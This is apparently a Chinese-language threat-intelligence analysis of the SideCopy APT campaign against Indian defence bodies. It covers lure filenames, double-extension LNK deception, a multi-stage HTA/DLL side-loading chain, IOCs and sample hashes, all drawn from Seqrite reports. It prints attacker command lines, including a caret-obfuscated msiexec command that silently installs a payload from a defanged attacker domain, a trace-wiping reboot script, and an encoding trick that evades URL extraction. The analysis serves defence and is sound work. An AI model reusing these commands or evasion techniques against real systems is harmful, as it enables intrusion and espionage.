# [APT] SideCopy仿冒防务通知借双扩展名文档图标LNK投放远控木马

* **攻击类型**：APT 鱼叉式网络钓鱼与社交诱捕（仿冒防务公文/桃色诱饵 + 压缩包内双扩展名伪装文档图标 LNK + MSHTA 无文件远程 HTA 加载 + 白程序 DLL 侧加载与远程安装器 MSI）
* **活跃时间与地区**：2019 年初至 2026 年 2 月（2019–2020 年白皮书溯源、2023 年 3–6 月密集波次、2025 年 5 月印巴停电演习热点波次、2026 年 2 月关联 APT36 变种） · 印度国防部门、军队与武装力量及国防研究与发展组织（DRDO）、印度国防部（MoD） · Seqrite 2023 年披露同一行动包含 3 条并行的 LNK 感染链、导致一名 DRDO 高级科学家因社交媒体桃色诱捕泄密被捕；关联巴基斯坦基础设施与 Contabo GmbH 多台 C2 服务器
* **涉事软件与样本**：
  * **伪装载体与诱饵文件**：压缩包 `Personal.zip`（MD5: `05eb7152bc79936bea431a4d8c97fb7b`）、`Performa’s feedback.zip`（MD5: `4c926c0081f7d2bf6fc718e1969b05be`）、`Asigma dated 22 May 23.zip`（MD5: `db49c75c40951617c4025678eb0abe90`）；双扩展名恶意快捷方式 `pessonal pic.png.lnk`（MD5: `1afc64e248b3e6e675fa31d516f0ee63`）、`Performa’s feedback.docx.lnk`（MD5: `49f3f2e28b9e284b4898fafa452322c0`）、`Asigma dated 22 May 23 .pdf.lnk`（MD5: `becbf20da475d21e2eba3b1fe48148eb`）、`Defence-Production-Policy-2020.docx.lnk`、`Image-8534-2020.jpg.lnk`、`MyDocument.docx.lnk`（MD5: `A338B76B18FF23FE986FD8AD45B3F6FC` / SHA-256: `1A2CF862D210F6D0B85FBF71974F3E1FBE1D637E2EF81F511EA64B55ED2423C7`）、`Sponsorship-Benefits.docx.lnk`（MD5: `DBDD56932730210F6556CC636AEB8A66` / SHA-256: `029FEED08A935BA7EC5186C3EA8AE7114910BA95011395F9A097BF2B069DA342`）；掩护诱饵文件 `Invitation Performa vis a vis feedback.docx`（MD5: `C5C2D8EB9F359E33C4F487F0D938C90C`）、`myPic.jpeg`（MD5: `2461F858671CBFFDF9088FA7E955F400`）、`2696 – 22 May 23.pdf`（MD5: `D77C15419409B315AC4E1CFAF9A02C87`）
  * **恶意家族与组件**：`ActionRAT` / `AllaKore_Remote`（Delphi 远控 `winms.exe`，SHA-256: `8C6AFF2224FDD54615EF99D32A6134C961B6D7D576B6FF94F6B228EB8AF855AF`）、恶意 DLL `DUser.dll`（SHA-256: `FB761A2DA4841F8739D33A682C5F2F39A033C7BA16430CE5785F7D51AB5D1537`、`92E9CEEDF28C99F90F8892AEC9D2FA413FF0F4F17C5B0316D05871E95993C3FA` 等；2023 年 MD5: `8f670928bc503b6db60fb8f12e22916e`、`13D4E8754FEF340CF3CF4F5A68AC9CDD`、`5D5B1AFF4CBE03602DF102DF8262F565`）、新型 .NET RAT（支持 18 条 C2 指令，2023 年 `preBotHta.dll` Stage-2 MD5: `28B35C143CF63CA2939FB62229D31D71`；白皮书期 `sihostt.exe` SHA-256: `A8D8A56CDA7E29DD64CF28B2BDAD19E8DCBF78E5900CF9CA53F952E9FD2452EB`）、HTA 加载器 `hta.dll` 与 `preBotHta.dll`、被滥用的合法白程序 `credwiz.exe`（SHA-256: `17EABFB88A164AA95731F198BD69A7285CC7F64ACD7C289062CD3979A4A2F5BF`；2023 年报告记录为 `cdrzip.exe / cridviz.exe`，MD5: `9B726550E4C82BBEB045150E75FEE720`）
  * **载荷托管与 C2 基础设施**：`elfinindia[.]com`（`/wp-includes/files/pictures/personal/Personal.zip`、`/man/d.hta`、`/fa/d.hta`、`/oth/hl/h.txt`、`/oth/dl/d.txt`）、`demo[.]smart-hospital[.]in`、`demo[.]smart-school[.]in`、`drivetoshare[.]com`（与 `updatedportal.com`、`socialistfourm.com`、`mailfourms.com` 同注册邮箱 `kingsmanfisher@gmail.com`，注册人 `Muhammad Talha` 位于巴基斯坦旁遮普邦拉瓦尔品第）、`mfahost[.]ddns[.]net`、`newsindia[.]ddns[.]net`、`tor-relay-2[.]innonetlife[.]com:6102`、`fincruitconsulting[.]in`、`gchindia[.]com`；C2 IP 包括 `144.126.143[.]138:8080/9813`、`66.219.22[.]252:9467`、`209.126.7[.]8:9467`、`173.212.224[.]110:6102`、`173.249.50[.]230:3245`、`144.91.91[.]236:6102`、`144.91.65[.]100:6102`、`164.68.108[.]22:6102`、`167.86.116[.]39`、`139.59.55[.]198`（多托管于 Contabo GmbH：`vmi312537[.]contaboserver[.]net`、`vmi296708[.]contaboserver[.]net`、`vmi314646[.]contaboserver[.]net`、`vmi192147[.]contaboserver[.]net`、`vmi268056[.]contaboserver[.]net`）
  * **关联本地实样**：
    * `BlackoutRehearsalPlan.msi`（`SideCopy-Blackout-MSI`）：SHA-256 `38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-Blackout-MSI_38384baa0c8686a6.msi`）
    * `Blackout-Rehearsal-Plan.pdf.lnk`（`SideCopy-APT`）：SHA-256 `9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-APT_9011883354aecb42.lnk`）
    * `APT36-MshtaPercent2E-LNK`：SHA-256 `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT36-MshtaPercent2E-LNK_5294335645605429.lnk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（防务公文鱼叉邮件与社交媒体桃色诱捕）

* **行为序列与强迫交互**：
  1. 自 2019 年初起，巴基斯坦背景的 SideCopy（Seqrite 研判其与 Transparent Tribe / APT36 存在从属或分支关联，长期刻意模仿 SideWinder APT 的模块命名与感染流程以混淆归因）持续针对印度国防部、印度军队及 DRDO 科研人员投放鱼叉邮件与社交媒体消息，包含直接携带 ZIP/RAR 附件的恶意邮件，以及嵌有恶意下载 URL（如托管在被控站点 `elfinindia[.]com`、`demo[.]smart-hospital[.]in`、`demo[.]smart-school[.]in`、`drivetoshare[.]com`）的诱导链接。
  2. **2023 年 3–6 月多主题定向波次（Seqrite 博客实证）**：攻击者构建了 3 条并行感染链，分别围绕防务采购、军方海外派驻选拔、导弹洁净室空调设计、风险津贴咨询及外事代表团等高敏内部议题，以及社交媒体平台（Facebook、Twitter、WhatsApp）虚假账号搭讪：
     * **链 1（桃色诱捕 Honeytrap）**：通过社交平台虚构账号向防务人员发送 `Personal.zip` 下载链接（`hxxps://elfinindia[.]com/wp-includes/files/pictures/personal/Personal.zip`），导致一名 DRDO 高级科学家落入圈套并泄露敏感信息被捕；
     * **链 2（DRDO 国防采购流程）**：投递 `Performa’s feedback.zip`，以 DRDO 国防采购程序（DPP）中的邀请函反馈表为主题诱导查阅；
     * **链 3（印度军方外派选拔）**：投递 `Asigma dated 22 May 23.zip`，以“军官海外任务选拔（Selection of Officers for Foreign Assignments）”及公文编号为饵；
     * **同期其他防务诱饵（2023 年 3–4 月）**：3 月向 DRDO 投递以 K4 导弹洁净室为主题的《暖通空调设计基准报告》（HVAC Air Conditioning Design Basis Report）及面向初级委任军官与士兵（JCOs & ORs）的《风险与艰苦津贴发放建议》；4 月向印度国防部投递《沙特阿拉伯代表团与印度武装部队医疗官员会晤》主题诱饵。
  3. **2025 年 5 月热点即时武器化波次（本地实样实证）**：2025 年 5 月 7 日印度全国实施民防停电演习当日，攻击者即投递紧贴热点的民防演习通知诱饵 `Blackout-Rehearsal-Plan.pdf.lnk`（`90118833`）与商业安装器封装样本 `BlackoutRehearsalPlan.msi`（`38384baa`）。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼压缩包、LNK 诱饵文件名及主题文案（英文原文与中文直译）】**
> * `"Invitation Performa"`（邀请函表格——DRDO 国防采购程序 DPP 主题）
> * `"Selection of Officers for Foreign Assignments"`（军官海外任务选拔）
> * `"HVAC Air Conditioning Design Basis Report"`（暖通空调设计基准报告——针对 DRDO K4 导弹洁净室）
> * `"Advisory on Grant of Risk & Hardship Allowance JCOs & ORs"`（面向 JCOs 与 ORs 发放风险与艰苦津贴的建议通知）
> * `"Saudi Arabia Delegation with Indian Armed Forces Medical Officials"`（沙特阿拉伯代表团与印度武装部队医疗官员会晤）
> * `"Defence-Production-Policy-2020.docx.lnk"`（2020 年国防生产政策）、`"Armed-Forces-Spl-Allowance-Order"`（武装部队特别津贴命令）、`"ParaMil-Forces-Spl-Allowance-Order"`（准军事部队特别津贴命令）
> * `"Blackout-Rehearsal-Plan.pdf.lnk"` / `"BlackoutRehearsalPlan.msi"`（停电演习预案）

#### 阶段 2：解压与双扩展名图标伪装欺骗（资源管理器诱导双击）

* **行为序列与强迫交互**：
  1. 受害者在系统资源管理器中解压 `Personal.zip`、`Performa’s feedback.zip` 或 `Asigma dated 22 May 23.zip` 等压缩包后，看到内部文件采用**双扩展名（如 `.png.lnk`、`.docx.lnk`、`.pdf.lnk`）**命名，且图标被刻意设定为真实的 PNG 图片、DOCX 文档或 PDF 文档图标（例如 2025-05-07 本地实样 `90118833` 与 2026-02-12 本地实样 `52943356` 均直接引用 `%ProgramFiles%\Microsoft\Edge\Application\msedge.exe` 图标以在 Windows 下呈现为 Edge PDF 文档图标）。
  2. 由于 Windows 默认隐藏已知文件扩展名（`.lnk`），受害者在界面中仅能看到 `pessonal pic.png`、`Performa’s feedback.docx`、`Asigma dated 22 May 23 .pdf` 或 `Blackout-Rehearsal-Plan.pdf`，误以为是正常办公公文或私人照片而直接双击打开。
* **真实诱骗原话 / 界面文案**：

> **【Seqrite 报告对双扩展名图标伪装手法的披露原话】**
> * `"LNKs have a double extension with document icons, to trick the victim into opening the file."`（LNK 快捷方式采用双扩展名并搭配文档图标，以诱骗受害者打开文件。）
> * `"Names of initial infection LNKs/Documents seems to be quite realistic and lure the victim into opening it."`（初始感染 LNK/文档的命名高度逼真，从而诱骗受害者将其打开。）

#### 阶段 3：双击触发掩护文档展示与无文件 HTA 内存加载

* **行为序列与强迫交互**：
  1. 受害者双击 `.lnk` 后，快捷方式目标直接调用 `mshta.exe` 访问远程 HTA 链接（2023 年波次分别指向 `elfinindia[.]com/wp-includes/files/pictures/man/d.hta`、`.../files/man/d.hta` 及 `.../files/fa/d.hta`），或通过 `cmd.exe` 脱字符混淆后调用 `msiexec.exe /q /i` 从 `gchindia[.]com/lib/pdf/Blackout-Rehearsal-Plan/wins/` 静默安装远程 MSI。
  2. 在标准 HTA 感染链中，Stage-1 HTA（基于 GitHub 开源工具 `CACTUSTORCH` 与 `DotNetToJScript` 构建）首先检测系统已安装的 `.NET` 版本，并在 `C:\ProgramData\script.js` 写入延时重启脚本（等待 900 秒后执行 `cmd.exe /k shutdown /r /t 0` 以在重启后清除 `mshta.exe` 运行痕迹）。
  3. 随后 Stage-1 HTA 通过 .NET 反序列化直接在内存中加载内嵌模块 `hta.dll`（无文件落盘）：`hta.dll` 将 Base64 + GZip 解码后的真实掩护文档（`myPic.jpeg`、`Invitation Performa vis a vis feedback.docx` 或 `2696 – 22 May 23.pdf`）释放至 `%temp%` 目录并立即在前台弹出打开，使受害者看到与其预期完全一致的公文或照片从而打消疑虑。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面弹窗文案（前台仅静默弹出正常掩护文档/图片）。

#### 阶段 4：杀软探测、白程序侧加载持久化与双通道远控窃密

* **行为序列与强迫交互**：
  1. 在受害者浏览掩护文档的同时，`hta.dll` 下载并解压 Stage-2 HTA（`tmphta.hta` / `Auto_tcp.hta`），再次通过 .NET 内存反序列化执行 `preBotHta.dll`。
  2. `preBotHta.dll` 中的 `PinkAgain()` 函数枚举受害主机上安装的印度常见杀毒软件产品列表，随后从 `System32` / `SysWOW64` 复制微软合法签名程序 `credwiz.exe`（在部分版本中亦为 `cdrzip.exe` / `cridviz.exe`）到 `C:\ProgramData\Adobe\credwiz.exe`（或其他变体目录如 `%PROGRAMDATA%\git\`、`%PROGRAMDATA%\dsk\`、`%ALLUSERSPROFILE%\microsoftsdk\`）。
  3. 同步释放恶意 `DUser.dll` 至同目录并写入启动项批处理 `C:\ProgramData\Adobe\addreg.bat`（添加注册表 `Run` 键值实现开机自启），随后启动 `credwiz.exe` 触发 DLL 侧加载执行 `DUser.dll`：
     * **ActionRAT / AllaKore_Remote 链路**：`DUser.dll`（导出函数 `cfileexists` 或 `DllMain`，早期版本连接 `173.212.224[.]110:6102` 接收 0–15 号指令）检查并执行 `%temp%\MicroSoft\winms.exe`（若缺失则读取同路径 `strcat.txt` 还原写出）；`winms.exe` 基于开源 Delphi 木马 `AllaKore_Remote`，连接 `173.249.50[.]230:3245`（及多个 Contabo GmbH 服务器）接收指令，其中在 2023 年波次中，ActionRAT 下载更大体积的二阶段变体，自动搜刮并外传受害者 `Desktop`、`Documents` 与 `Download` 目录下的全部文档和图片。
     * **新型 .NET RAT 链路（2020–2023 年持续演化）**：在 `Startup` 启动目录或由 `preBotHta.dll` Stage-2 内存加载未混淆的 .NET RAT（早期样本 `sihostt.exe`，2023 年模块亦为 `preBotHta.dll` Stage-2），支持 14 至 18 条远控指令（包括文件上传/下载与执行、进程信息采集与强杀、目录遍历/创建/重命名/删除、剪贴板读取与篡改、屏幕截图、ShellExecute 命令执行等）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **Stage-1 HTA 延时重启擦除运行痕迹脚本（Seqrite 白皮书披露 `C:\ProgramData\script.js` 原文）**：
   ```javascript
   var shell = new ActiveXObject('WScript.Shell');
   WScript.Sleep(900000);
   var exec = shell.Exec('cmd.exe /k shutdown /r /t 0');
   exec.StdIn.Close();
   ```
2. **多版本演进 PDB 路径实证（体现持续追踪杀软检出后的高频迭代，Seqrite 2020/2023 披露）**：
   * `E:\Packers\CyberLink\Latest Source\Multithread Protocol Architecture\side projects\First Stage\HTTP Arsenal Main\Clinet\app\Release\app.pdb`
   * `F:\Packers\CyberLink\Latest Source\Multithread Protocol Architecture\Final Version\DUser\Release\x86\DUser.pdb`
   * `E:\OpenRATs\NigthFury\NightFury HTA upload\preBotHta\obj\Debug\preBotHta.pdb`
   * `D:\Pkgs\Project\Cyrus_HTA1+HTTP_HTA2+VNext_HTA3\hta\obj\Debug\hta.pdb`
   * `D:\Pkgs\Project\Standalone_HTA_With_Startup_Path\Project\preBotHta\obj\Debug\preBotHta.pdb`
3. **本地在野实样静态字节特征（已落盘校验）**：
   * **SideCopy 逐字符脱字符 `^` 混淆 LNK（`90118833`，2,151 字节，2025-05-07）**：目标指向 `C:\Windows\System32\cmd[.]exe`，参数采用 Windows 命令解释器转义符 `^` 逐字符打散命令行与 URL：`/c m^s^i^e^x^e^c[.]exe /q /i h^t^t^p^s^:^/^/^g^c^h^i^n^d^i^a[.]^c^o^m/^l^i^b^/^p^d^f^/^B^l^a^c^k^o^u^t^-^R^e^h^e^a^r^s^a^l^-^P^l^a^n^/^w^i^n^s^/`；图标位置引用 `%ProgramFiles%\Microsoft\Edge\Application\msedge[.]exe` 伪装 PDF 文档，内含构建特征 `team-alpha` 与 SID `S-1-5-21-3891014598-3777235882-1531087752-1001`。
   * **SideCopy 停电演习商业安装器 MSI（`38384baa`，5,405,184 字节，2025-05-07）**：文件头魔数 `0xd0cf11e0`（OLE2 复合文档 / MSI），原始交付名 `BlackoutRehearsalPlan.msi`，公开情报标记其利用正版 `Advanced Installer 19.9` 打包封装；本地静态字节提取确认包含 Adobe XMP 与 W3C SVG 资源元数据（`hxxp://ns[.]adobe[.]com/xap/1[.]0/`、`hxxp://www[.]w3[.]org/2000/svg`）。
   * **关联 APT36 膨胀 LNK（`52943356`，1,679,049 字节，2026-02-12）**：文件头魔数 `0x4c000000`，通过大体积填充膨胀至 1.67 MB，二进制内含 `mshta.exe`、`System32` 路径与 Edge PDF 图标引用；外部分析记录其参数采用 URL 主机名点号百分号编码 `%2E` 绕过正则提取（`hxxps://santepluspharma%2Ecom/assets/js/nsa/flr/sal`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Seqrite: Double Action, Triple Infection, and a New RAT: SideCopy's Persistent Targeting of Indian Defence](https://www.seqrite.com/blog/double-action-triple-infection-and-a-new-rat-sidecopys-persistent-targeting-of-indian-defence)
  * [Seqrite Whitepaper: Operation SideCopy](https://www.seqrite.com/documents/en/white-papers/Seqrite-WhitePaper-Operation-SideCopy.pdf)
* **真实下载样本**（来源池：MalwareBazaar）：
  * `SideCopy-Blackout-MSI`（`BlackoutRehearsalPlan.msi`）| SHA-256: `38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-Blackout-MSI_38384baa0c86_38384baa0c8686a607964c950b573a7e1cedb11068811da7d63495324b0a11c1.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-Blackout-MSI_38384baa0c8686a6.msi`
  * `SideCopy-APT`（`Blackout-Rehearsal-Plan.pdf.lnk`）| SHA-256: `9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-APT_9011883354ae_9011883354aecb42135e1793f2b7f4329e97a4df84e072769301c13fb310464e.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-APT_9011883354aecb42.lnk`
  * `APT36-MshtaPercent2E-LNK` | SHA-256: `5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT36-MshtaPercent2E-LNK_529433564560_5294335645605429e30ebe5cecc144387ec5e424aa0661e8e615edc358afde14.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT36-MshtaPercent2E-LNK_5294335645605429.lnk`
